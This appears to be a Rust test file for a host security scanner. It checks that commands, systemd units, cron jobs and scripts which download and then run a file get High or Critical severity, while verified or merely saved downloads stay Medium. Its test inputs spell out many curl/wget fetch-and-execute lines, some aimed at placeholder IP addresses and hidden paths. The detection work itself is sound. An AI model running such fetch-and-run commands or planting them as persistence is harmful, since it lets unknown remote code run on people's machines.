//! A file that is downloaded and then run, in one command line, in the lines of a unit and in a
//! script: High, Critical when it comes from a bare address. Checked, unpacked or only saved
//! downloads stay as they were. Made-up lines and files.

use scanner::modules::common::analyze_command;
use scanner::report::Report;
use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn worst(line: &str) -> Option<Severity> {
    analyze_command(line, &Config::default()).iter().map(|i| i.severity).max()
}

fn write(root: &Path, abs: &str, content: &str, mode: u32) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
}

fn scan(root: &Path) -> Report {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\n", 0o644);
    write(root, "/var/lib/dpkg/info/base-passwd.list", "/etc/passwd\n", 0o644);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_download_that_the_line_runs_is_high() {
    for line in [
        "curl -so /opt/.x https://example.org/x; sh /opt/.x",
        "wget -O /opt/a https://example.org/a && chmod +x /opt/a && /opt/a",
        "wget -q https://example.org/tool.sh && bash tool.sh",
        "curl -fsSLO https://example.org/get.sh; sh ./get.sh",
        "curl -s https://example.org/a > /var/cache/dl/a; chmod 755 /var/cache/dl/a; /var/cache/dl/a",
        "curl -so /var/cache/dl/a https://example.org/a; mv /var/cache/dl/a /usr/local/bin/b; /usr/local/bin/b",
        "curl -so /var/cache/dl/a https://example.org/a && cp /var/cache/dl/a /opt/ && /opt/a",
        "curl --output=/var/cache/dl/p.py https://example.org/p.py; python3 /var/cache/dl/p.py",
    ] {
        assert_eq!(worst(line), Some(Severity::High), "{line}");
    }
}

#[test]
fn a_download_from_a_bare_address_that_is_run_is_critical() {
    for line in [
        "curl -so /opt/.x http://203.0.113.9/x; sh /opt/.x",
        "wget -O /var/cache/dl/k http://[2001:db8::9]:8080/k && /var/cache/dl/k",
    ] {
        assert_eq!(worst(line), Some(Severity::Critical), "{line}");
    }
}

#[test]
fn checked_unpacked_and_only_saved_downloads_stay_medium() {
    for line in [
        "curl -so /var/cache/dl/a.tgz https://example.org/a.tgz && tar xzf /var/cache/dl/a.tgz -C /opt && /opt/a/install",
        "curl -so x.sh https://example.org/x.sh && sha256sum -c x.sh.sha256 && sh x.sh",
        "curl -so x.sh https://example.org/x.sh && echo 'abc  x.sh' | sha256sum --check && sh x.sh",
        "wget -O /var/cache/dl/k.deb https://example.org/k.deb && dpkg -i /var/cache/dl/k.deb",
        "curl -so /var/cache/list.txt https://example.org/list.txt",
        "sh /opt/run.sh; curl -so /opt/run.sh https://example.org/run.sh",
    ] {
        assert_eq!(worst(line), Some(Severity::Medium), "{line}: {:?}", analyze_command(line, &Config::default()));
    }
}

#[test]
fn a_unit_whose_lines_download_and_run_a_file_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/systemd/system/fetch.service",
        "[Service]\nExecStartPre=/usr/bin/wget -O /opt/a https://example.org/a\nExecStartPre=/bin/chmod +x /opt/a\nExecStart=/opt/a\n",
        0o644,
    );
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-SYSTEMD-EXEC").map(|f| f.severity).collect();
    assert_eq!(
        found,
        [Severity::High],
        "{:?}",
        report.findings.iter().map(|f| (&f.rule, f.severity)).collect::<Vec<_>>()
    );
}

#[test]
fn a_script_that_downloads_a_file_on_one_line_and_runs_it_on_another_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/cron.d/update", "*/30 * * * * root /usr/local/sbin/update.sh\n", 0o644);
    write(
        root,
        "/usr/local/sbin/update.sh",
        "#!/bin/sh\ncurl -so /var/cache/dl/.u https://example.org/u\nchmod +x /var/cache/dl/.u\n/var/cache/dl/.u\n",
        0o755,
    );
    let report = scan(root);
    let worst = report
        .findings
        .iter()
        .filter(|f| {
            f.evidence.contains("/usr/local/sbin/update.sh") || f.subjects.iter().any(|s| s.contains("update.sh"))
        })
        .map(|f| f.severity)
        .max();
    assert!(
        worst.is_some_and(|s| s >= Severity::High),
        "{:?}",
        report.findings.iter().map(|f| (&f.rule, f.severity, &f.evidence)).collect::<Vec<_>>()
    );
}

/// The worst finding of a scan of a computer with this one file, among those that name it.
fn worst_about(path: &str, content: &str, mode: u32) -> Option<Severity> {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, path, content, mode);
    let name = path.rsplit('/').next().expect("name");
    let report = scan(root);
    report
        .findings
        .iter()
        .filter(|f| f.evidence.contains(name) || f.subjects.iter().any(|s| s.contains(name)))
        .map(|f| f.severity)
        .max()
}

#[test]
fn a_download_run_in_the_code_of_sh_c_is_high() {
    for line in [
        "/bin/sh -c \"curl -so /opt/q http://example.org/q; sh /opt/q\"",
        "bash -c \"wget -qO /opt/q https://example.org/q; bash /opt/q\"",
        "bash -ec 'curl -so /opt/q https://example.org/q && chmod +x /opt/q && /opt/q'",
        "curl -so /opt/q https://example.org/q; sh -c 'sh /opt/q'",
    ] {
        assert_eq!(worst(line), Some(Severity::High), "{line}");
    }
    assert_eq!(worst("sh -c \"curl -so /opt/q http://203.0.113.9/q; sh /opt/q\""), Some(Severity::Critical));
    // in a unit, in cron and in a script
    let unit = "[Service]\nExecStart=/bin/sh -c \"curl -so /opt/q http://example.org/q; sh /opt/q\"\n";
    assert_eq!(worst_about("/etc/systemd/system/q.service", unit, 0o644), Some(Severity::High));
    let cron = "*/5 * * * * root /bin/sh -c \"curl -so /opt/q http://example.org/q; sh /opt/q\"\n";
    assert_eq!(worst_about("/etc/cron.d/q", cron, 0o644), Some(Severity::High));
    write_script_and_expect("#!/bin/sh\nbash -c \"wget -qO /opt/q https://example.org/q; bash /opt/q\"\n");
}

fn write_script_and_expect(script: &str) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/cron.d/update", "*/30 * * * * root /usr/local/sbin/update.sh\n", 0o644);
    write(root, "/usr/local/sbin/update.sh", script, 0o755);
    let report = scan(root);
    let worst = report
        .findings
        .iter()
        .filter(|f| {
            f.evidence.contains("/usr/local/sbin/update.sh") || f.subjects.iter().any(|s| s.contains("update.sh"))
        })
        .map(|f| f.severity)
        .max();
    assert!(
        worst.is_some_and(|s| s >= Severity::High),
        "{script}: {:?}",
        report.findings.iter().map(|f| (&f.rule, f.severity, &f.evidence)).collect::<Vec<_>>()
    );
}

#[test]
fn a_download_run_from_its_folder_after_cd_is_high() {
    for line in [
        "curl -so /opt/q https://example.org/q; cd /opt; ./q",
        "curl -so /opt/q https://example.org/q && cd /opt && sh q",
        "cd /opt && curl -so q https://example.org/q && /opt/q",
        "cd /var && curl -so cache/q https://example.org/q && cd cache && ./q",
    ] {
        assert_eq!(worst(line), Some(Severity::High), "{line}");
    }
    // another folder's file of the same name is another file
    assert_eq!(worst("curl -so /opt/q https://example.org/q; cd /srv; ./q"), Some(Severity::Medium));
    write_script_and_expect("#!/bin/sh\ncurl -so /opt/q https://example.org/q\ncd /opt\n./q\n");
}

#[test]
fn only_a_check_of_the_downloaded_file_counts() {
    for line in [
        "curl -so /opt/q https://example.org/q; md5sum /etc/hostname; sh /opt/q",
        "curl -so /opt/q https://example.org/q && sha256sum /opt/other && sh /opt/q",
    ] {
        assert_eq!(worst(line), Some(Severity::High), "{line}");
    }
    // real installers: a list of sums read with -c, or the file's signature
    for line in [
        "curl -so x.sh https://example.org/x.sh && sha256sum -c x.sh.sha256 && sh x.sh",
        "curl -so /opt/q https://example.org/q && gpg --verify /opt/q.asc /opt/q && sh /opt/q",
        "curl -so /opt/q https://example.org/q && curl -so /opt/q.asc https://example.org/q.asc && gpg --verify /opt/q.asc && sh /opt/q",
        "cd /opt && curl -so q https://example.org/q && sha256sum /opt/q && ./q",
    ] {
        assert_eq!(worst(line), Some(Severity::Medium), "{line}: {:?}", analyze_command(line, &Config::default()));
    }
}

#[test]
fn a_unit_that_runs_a_file_before_the_line_that_fetches_it_in_the_file_is_high() {
    let unit = "[Service]\nExecStart=/opt/a\nExecStartPre=/bin/chmod +x /opt/a\nExecStartPre=/usr/bin/wget -O /opt/a https://example.org/a\n";
    assert_eq!(worst_about("/etc/systemd/system/late.service", unit, 0o644), Some(Severity::High));
    // a unit whose file is run first and fetched again when it stops is not
    let unit = "[Service]\nExecStart=/opt/a\nExecStopPost=/usr/bin/wget -O /opt/a https://example.org/a\n";
    assert!(worst_about("/etc/systemd/system/after.service", unit, 0o644).is_some_and(|s| s < Severity::High));
}
